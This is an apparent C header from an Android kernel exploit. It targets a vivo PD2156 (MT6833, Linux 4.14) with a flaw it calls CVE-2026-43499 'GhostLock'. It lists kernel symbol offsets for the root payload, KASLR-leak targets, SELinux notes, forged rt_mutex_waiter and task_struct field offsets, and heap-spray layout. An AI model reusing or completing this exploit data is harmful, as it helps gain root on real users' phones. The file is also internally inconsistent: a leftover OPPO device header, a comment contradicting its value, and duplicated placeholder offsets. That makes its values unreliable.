/* SPDX-License-Identifier: AGPL-3.0-only */
/* PD2156 (vivo Y76s / MT6833 / 4.14.186+) target profile — OPPO-schema
 * GENERATED DRAFT 2026-11-25. TODO 值 = 0xDEAD0000，禁止上机（需 __rela_dyn/反汇编补齐）。
 * 已确认：函数符号偏移=本机 vmlinux.elf 实测；task pi_* 与 prio=本机反汇编实测；
 *         KIMAGE_TEXT_BASE=0xffffff8008080000 (_text)，P0_PHYS_OFFSET=0x40000000，
 *         P0_KERNEL_PHYS_LOAD=0x40080000 (待物理别名自校验)，PSELECT_WAITER_WORD_SHIFT=6。
 */
#ifndef TARGET_H
#define TARGET_H

/*
 * OPPO PCKM00 (OP4A57) — SM6150, Android 11, Linux 4.14.180-perf+
 * Target offsets for CVE-2026-43499 (GhostLock) adaptation.
 *
 * - Symbol offsets relative to KIMAGE_TEXT_BASE (_text) from vmlinux_to_elf
 *   kallsyms extraction (report.md section 4).
 * - Struct offsets generated from real linux-4.14.180 arm64 defconfig via
 *   arch/arm64/kernel/asm-offsets.c (cross-compiled with NDK r29 clang).
 */

#define BUILD_VARIANT_LABEL "vivo_PD2156_mt6833_4.14.186"

/* 48-bit VA with 4K pages, 2MiB block mapping, KPTI (CONFIG_UNMAP_KERNEL_AT_EL0) */
#define KIMAGE_TEXT_BASE 0xffffff8008080000ULL  /* vmlinux_to_elf _text */
#define P0_PAGE_OFFSET 0xffffffc000000000ULL   /* 48-bit VA PAGE_OFFSET */
#define P0_PHYS_OFFSET 0x40000000ULL
/* _text absolute physical address: __pa(_text) = PHYS_OFFSET + 0x08080000.
 * P0_KERNEL_PHYS_DELTA (=0x08080000) is what turns the linear-map alias of
 * _text back into KIMAGE_TEXT_BASE. */
#define P0_KERNEL_PHYS_LOAD 0x40080000ULL
#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
/* Scan the direct map RAM window (mm_cachep objects live in the linear map).
 * 8GB covers typical 6-8GB devices; larger windows are slower to brute-force. */
#define KERNELSNITCH_IDENTITY_END 0xffffffffc0000000ULL   /* 线性映射末端 1GB 对齐（避免回绕） */

/* pselect waiter word shift: 4.14 uses 2 (fd_set word layout) */
#define PSELECT_WAITER_WORD_SHIFT 6

/* --- Symbol offsets (relative to KIMAGE_TEXT_BASE) --- */

/* Root payload */
#define INIT_TASK_OFF 0x244d900ULL   /* PD2156 verified */

/* KASLR / memory layout */
#define ROOT_TASK_GROUP_OFF 0x267b6c0ULL   /* TODO: extract from __rela_dyn/disasm */

/* Ashmem (Android) */
#define ASHMEM_MISC_FOPS_OFF 0x2591710ULL   /* PD2156: miscdevice.fops 字段 = ASHMEM_MISC_OFF+0x10 (rela.dyn 验证) */
#define ASHMEM_MISC_OFF 0x2591700ULL   /* PD2156 __rela_dyn */
#define ASHMEM_IOCTL_OFF 0x00f34d50ULL   /* PD2156 verified */
#define ASHMEM_COMPAT_IOCTL_OFF 0xf3541cULL   /* PD2156 verified */
#define ASHMEM_MMAP_OFF 0x00f35468ULL   /* PD2156 verified */
#define ASHMEM_OPEN_OFF 0x00f355e8ULL   /* PD2156 verified */
#define ASHMEM_RELEASE_OFF 0x00f3567cULL   /* PD2156 verified */

/* file_operations / llseek / splice */
#define GENERIC_FILE_SPLICE_READ_OFF 0x0042df48ULL   /* PD2156 verified */

/* Configfs (4.14 legacy .read/.write/.bin_attrs) */
#define CONFIGFS_READ_BIN_FILE_OFF 0x0049dce0ULL   /* PD2156 verified */
#define CONFIGFS_WRITE_BIN_FILE_OFF 0x0049df14ULL   /* PD2156 verified */

/* Slab / memory allocator */
#define KMALLOC_CACHES_OFF 0x1c819f0ULL   /* PD2156 verified */

/* SELinux / LSM */

/* CVE-2026-43499 trigger path (rtmutex PI / futex) */
#define FUTEX_LOCK_PI_OFF 0x002a5638ULL   /* PD2156 verified */

/* Symbolics */

#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define GENERIC_FILE_SPLICE_READ (KIMAGE_TEXT_BASE + GENERIC_FILE_SPLICE_READ_OFF)
#define CONFIGFS_READ_BIN_FILE (KIMAGE_TEXT_BASE + CONFIGFS_READ_BIN_FILE_OFF)
#define CONFIGFS_WRITE_BIN_FILE (KIMAGE_TEXT_BASE + CONFIGFS_WRITE_BIN_FILE_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define FUTEX_LOCK_PI (KIMAGE_TEXT_BASE + FUTEX_LOCK_PI_OFF)

/* 4.14 ashmem: fops has open/release/read_iter/llseek/mmap/ioctl/compat_ioctl.
 * NO show_fdinfo, NO copy_splice_read -> use generic_file_splice_read. */

/* --- SLIDE (KASLR leak) ---
 * 4.14 nfnetlink_log: static struct nfulnl_instance *loggers[NPROTO]
 * at kallsyms `loggers` (0xffffff800a213888). random.c keeps the boot_id
 * UUID in `sysctl_bootid` (0xffffff800a6a36c0), served by proc_do_uuid. */
#define SLIDE_LOGGERS_0_1_OFF 0x24fa320ULL   /* TODO: extract from __rela_dyn/disasm */
#define SLIDE_NFULNL_LOGGER_OFF 0x24fa320ULL   /* TODO: extract from __rela_dyn/disasm */
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x24fa338ULL   /* TODO: extract from __rela_dyn/disasm */
#define SLIDE_SYSCTL_BOOTID_OFF 0x24fa320ULL   /* TODO: extract from __rela_dyn/disasm */
#define SLIDE_INIT_TASK_OFF 0x244d900ULL   /* TODO: extract from __rela_dyn/disasm */
#define SLIDE_ROOT_TASK_GROUP_OFF 0x267b6c0ULL   /* TODO: extract from __rela_dyn/disasm */

#define SLIDE_LOGGERS_0_1_IMAGE (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_NFULNL_LOGGER_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)

/* --- 4.14 selinux: enforcing lives inside struct selinux_state.
 * kallsyms: selinux_state (0x025b19d8), selinux_enforcing_boot (0x02904000).
 * No blob_sizes (that is 6.x LSM framework); cred->security points straight
 * at struct task_security_struct { u32 osid; u32 sid; ... }. */
#define SELINUX_KERNEL_SID 1

/* --- skb payload layout (page-filler offsets, page-aligned) --- */
#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FOPS_OFF 0x1000
#define FOPS_TABLE_OFF FOPS_OFF
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

/* --- rt_mutex_waiter (4.14, kernel/locking/rtmutex_common.h) --- */
#define FAKE_WAITER_TREE_PRIO_OFF 0x40ULL
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x48ULL
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x18ULL
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40ULL
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48ULL
#define FAKE_WAITER_TASK_OFF 0x30ULL
#define FAKE_WAITER_LOCK_OFF 0x38ULL
#define FAKE_WAITER_WAKE_STATE_OFF 0x58ULL
#define FAKE_WAITER_WW_CTX_OFF 0x60ULL

#define FAKE_TASK_USAGE_OFF 0x78ULL
#define FAKE_TASK_PRIO_OFF 0xbcULL
#define FAKE_TASK_NORMAL_PRIO_OFF 0xc4ULL
#define FAKE_TASK_TASK_GROUP_OFF 0x378ULL
#define FAKE_TASK_PI_LOCK_OFF 0x8bcULL
#define FAKE_TASK_PI_WAITERS_OFF 0x8c8ULL
#define FAKE_TASK_PI_TOP_TASK_OFF 0x8d8ULL
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x8e0ULL



/* --- rt_mutex_waiter (4.14, kernel/locking/rtmutex_common.h) --- */

/* --- rt_mutex (4.14, include/linux/rtmutex.h) --- */

/* --- task_struct (4.14, from asm-offsets.h) --- */
/* 4.14 arm64 task_struct.seccomp = 0x6f0 (verified via offsetof compile). */

/* --- thread_info (4.14, embedded in task_struct) --- */

/* --- cred (4.14) --- */

/* --- pipe_buffer (4.14) --- */

/* --- pipe_inode_info (4.14, verified via asm-offsets) ---
 * NOTE: 4.14 uses legacy nrbufs/curbuf/buffers model (NO head/tail/ring_size).
 * The physrw primitives do NOT depend on these indices, so only bufs matters.
 */

/* --- struct file (4.14) --- */

/* --- struct path / dentry / inode (4.14) --- */

/* --- files_struct / fdtable (4.14) --- */

/* --- nsproxy / ns_common (4.14) ---
 * NOTE: 4.14 nsproxy has NO pid_ns field (pid namespace not part of nsproxy).
 */

/* --- seq_file (4.14) --- */

/* --- configfs_buffer (4.14, fs/configfs/file.c) --- */

/* --- file_operations (4.14, arm64, verified via asm-offsets from real source) --- */
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_UNLOCKED_IOCTL_OFF 0x48
#define FOPS_IOCTL_OFF FOPS_UNLOCKED_IOCTL_OFF
#define FOPS_COMPAT_IOCTL_OFF 0x50
#define FOPS_MMAP_OFF 0x58
#define FOPS_OPEN_OFF 0x60
#define FOPS_RELEASE_OFF 0x70
#define FOPS_SPLICE_READ_OFF 0xb8
#define FOPS_SHOW_FDINFO_OFF 0xd0

/* --- mm_struct / vm_area_struct (4.14) --- */

/* --- misc */


/* --- PD2156 4.14 fake-task / slide 追加（本机实测）--- */
#define FAKE_TASK_STATE_OFF 0x68
#define FAKE_TASK_ON_RQ_OFF 0xb4
#define FAKE_TASK_SCHED_CLASS_OFF 0xd0
#define FAIR_SCHED_CLASS_OFF 0x1b2f0b8   /* fair_sched_class @0xffffff8009baf0b8 */
#define FAIR_SCHED_CLASS (KIMAGE_TEXT_BASE + FAIR_SCHED_CLASS_OFF)
#define FAKE_TASK_STATE (0)
#define SLIDE_LEAKED_IMAGE_OFF 0x14fa2bcULL  /* &"boot_id" 静态串地址偏移(VA=0xffffff80099250a2) */

/* --- 设备守卫（payload 启动 fail-fast） --- */
#ifndef GUARD_KERNEL_RELEASE
#define GUARD_KERNEL_RELEASE   "4.14.186+"
#endif

/* --- KernelSnitch（PD2156 实测参数）--- */
#ifndef KSNITCH_FUTEX_HASHSIZE
#define KSNITCH_FUTEX_HASHSIZE 2048   /* roundup_pow_of_two(256*num_possible_cpus()), NR_CPUS=8 */
#endif
#ifndef KSNITCH_MM_STRIDE_A
#define KSNITCH_MM_STRIDE_A 0x370     /* sizeof(mm_struct)（fork_init: kmem_cache_create size=0x370） */
#endif
#ifndef KSNITCH_MM_STRIDE_B
#define KSNITCH_MM_STRIDE_B 0x380     /* SLAB_HWCACHE_ALIGN 后 SLUB 对象步长 */
#endif
#endif
